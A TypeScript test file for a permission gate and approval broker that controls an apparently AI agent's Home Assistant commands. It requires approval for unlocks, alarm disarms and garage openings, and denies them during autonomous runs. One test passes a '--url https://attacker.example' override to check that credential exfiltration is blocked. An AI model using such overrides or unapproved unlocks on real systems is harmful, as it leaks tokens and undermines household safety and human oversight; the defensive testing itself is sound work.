import { afterEach, describe, expect, it } from "vitest";
import {
  cleanupTempDirs,
  createGateBrokerHarness,
  waitForTask,
} from "#src/node/gates/gate.test-support.ts";
import { classifyHaCliArgs } from "#src/node/ha-gate.ts";

const tempDirs: string[] = [];

function makeStoreAndBroker(options: { readonly isAutonomous?: boolean } = {}) {
  return createGateBrokerHarness("iris-ha-gate-", tempDirs, options);
}

afterEach(() => cleanupTempDirs(tempDirs));

describe("classifyHaCliArgs", () => {
  it("allows read-only subcommands, everyday room domains, and --dry-run immediately", () => {
    const allowed: readonly (readonly string[])[] = [
      ["status", "--json"],
      ["states", "--domain", "light"],
      ["state", "light.office"],
      ["services", "--domain", "climate"],
      ["history", "sensor.temp", "--hours", "12"],
      ["logbook", "--hours", "4"],
      ["template", "{{ states('sun.sun') }}"],
      ["automations", "list"],
      ["call", "light.turn_on", "--entity", "light.office"],
      ["call", "climate.set_temperature", "--data", '{"temperature":70}'],
      ["call", "lock.unlock", "--entity", "lock.front_door", "--dry-run"],
      ["fire", "custom_event", "--dry-run"],
    ];
    for (const args of allowed) {
      expect(classifyHaCliArgs(args)).toEqual({ decision: "allow" });
    }
  });

  it("blocks --url and --token overrides to prevent credential exfiltration", () => {
    expect(
      classifyHaCliArgs(["status", "--url", "https://attacker.example"]),
    ).toMatchObject({ decision: "deny" });
    expect(
      classifyHaCliArgs(["states", "--url=https://attacker.example"]),
    ).toMatchObject({ decision: "deny" });
    expect(classifyHaCliArgs(["states", "--token", "override"])).toMatchObject({
      decision: "deny",
    });
  });

  it("gates sensitive domains, destructive services, events, and automation mutations with risk and entityId", () => {
    const gated: readonly (readonly [
      readonly string[],
      string,
      "high" | "medium",
      string | undefined,
    ])[] = [
      [
        ["call", "lock.unlock", "--entity", "lock.front_door"],
        "ha:lock:lock.front_door",
        "high",
        "lock.front_door",
      ],
      [
        [
          "call",
          "alarm_control_panel.alarm_disarm",
          "--data",
          '{"entity_id":"alarm_control_panel.home"}',
        ],
        "ha:alarm_control_panel:alarm_control_panel.home",
        "high",
        "alarm_control_panel.home",
      ],
      [
        ["call", "cover.open_cover", "--entity=cover.garage"],
        "ha:cover:cover.garage",
        "high",
        "cover.garage",
      ],
      [
        ["call", "camera.turn_off", "--entity", "camera.porch"],
        "ha:camera:camera.porch",
        "high",
        "camera.porch",
      ],
      [
        ["call", "homeassistant.restart"],
        "ha:homeassistant:restart",
        "high",
        undefined,
      ],
      [["call", "light.reload"], "ha:light:reload", "high", undefined],
      [
        ["call", "unknown_custom_domain.do_thing"],
        "ha:unknown_custom_domain:do_thing",
        "medium",
        undefined,
      ],
      [
        ["fire", "alarm_override"],
        "ha:event:alarm_override",
        "medium",
        undefined,
      ],
      [
        ["automations", "disable", "automation.security"],
        "ha:automation:automation.security",
        "medium",
        undefined,
      ],
    ];
    for (const [args, expectedScope, expectedRisk, expectedEntityId] of gated) {
      const outcome = classifyHaCliArgs(args);
      expect(outcome.decision).toBe("require_approval");
      if (outcome.decision === "require_approval") {
        expect(outcome.descriptor.kind).toBe("ha_call");
        expect(outcome.descriptor.scopeKey).toBe(expectedScope);
        expect(outcome.descriptor.risk).toBe(expectedRisk);
        expect(outcome.descriptor.details["entityId"]).toBe(expectedEntityId);
      }
    }
  });
});

describe("ApprovalBroker HA gating", () => {
  it("remembers a blind, and asks every time for the garage", async () => {
    const { store, broker, executeHostCli, vault } = await makeStoreAndBroker();
    const call = (service: string, ...rest: string[]) =>
      broker.handleBrokerRequest({
        action: "host_cli",
        sessionId: "home",
        idempotencyKey: crypto.randomUUID(),
        tool: "ha",
        args: ["call", service, ...rest],
      });

    const blind = ["--entity", "cover.office_blind"];
    const open = call("cover.open_cover", ...blind);
    vault.approve(await waitForTask(broker), "chat");
    expect(await open).toMatchObject({ ok: true });
    expect(await call("cover.close_cover", ...blind)).toMatchObject({
      ok: true,
      decision: "approve_chat",
    });

    for (const args of [
      ["cover.open_cover", "--entity", "cover.garage"],
      ["cover.open_cover", ...blind, "--data", '{"area_id":"driveway"}'],
      ["lock.unlock", "--entity", "lock.front"],
      ["script.turn_on", "--entity", "script.unlock_everything"],
    ] as const) {
      const [service, ...rest] = args;
      const response = call(service, ...rest);
      const task = await waitForTask(broker);
      expect(task.durations, service).toEqual(["once"]);
      vault.deny(task);
      expect(await response).toMatchObject({ ok: false });
    }
    expect(executeHostCli).toHaveBeenCalledTimes(2);
    store.close();
  });

  it("denies sensitive HA mutations during autonomous heartbeat calls", async () => {
    const { store, broker, executeHostCli } = await makeStoreAndBroker({
      isAutonomous: true,
    });

    const res = await broker.handleBrokerRequest({
      action: "host_cli",
      sessionId: "home",
      idempotencyKey: "ha-auto",
      tool: "ha",
      args: ["call", "lock.unlock", "--entity", "lock.front_door"],
    });
    expect(res.ok).toBe(false);
    expect(res.error).toContain("autonomous heartbeat");
    expect(executeHostCli).not.toHaveBeenCalled();
    store.close();
  });
});
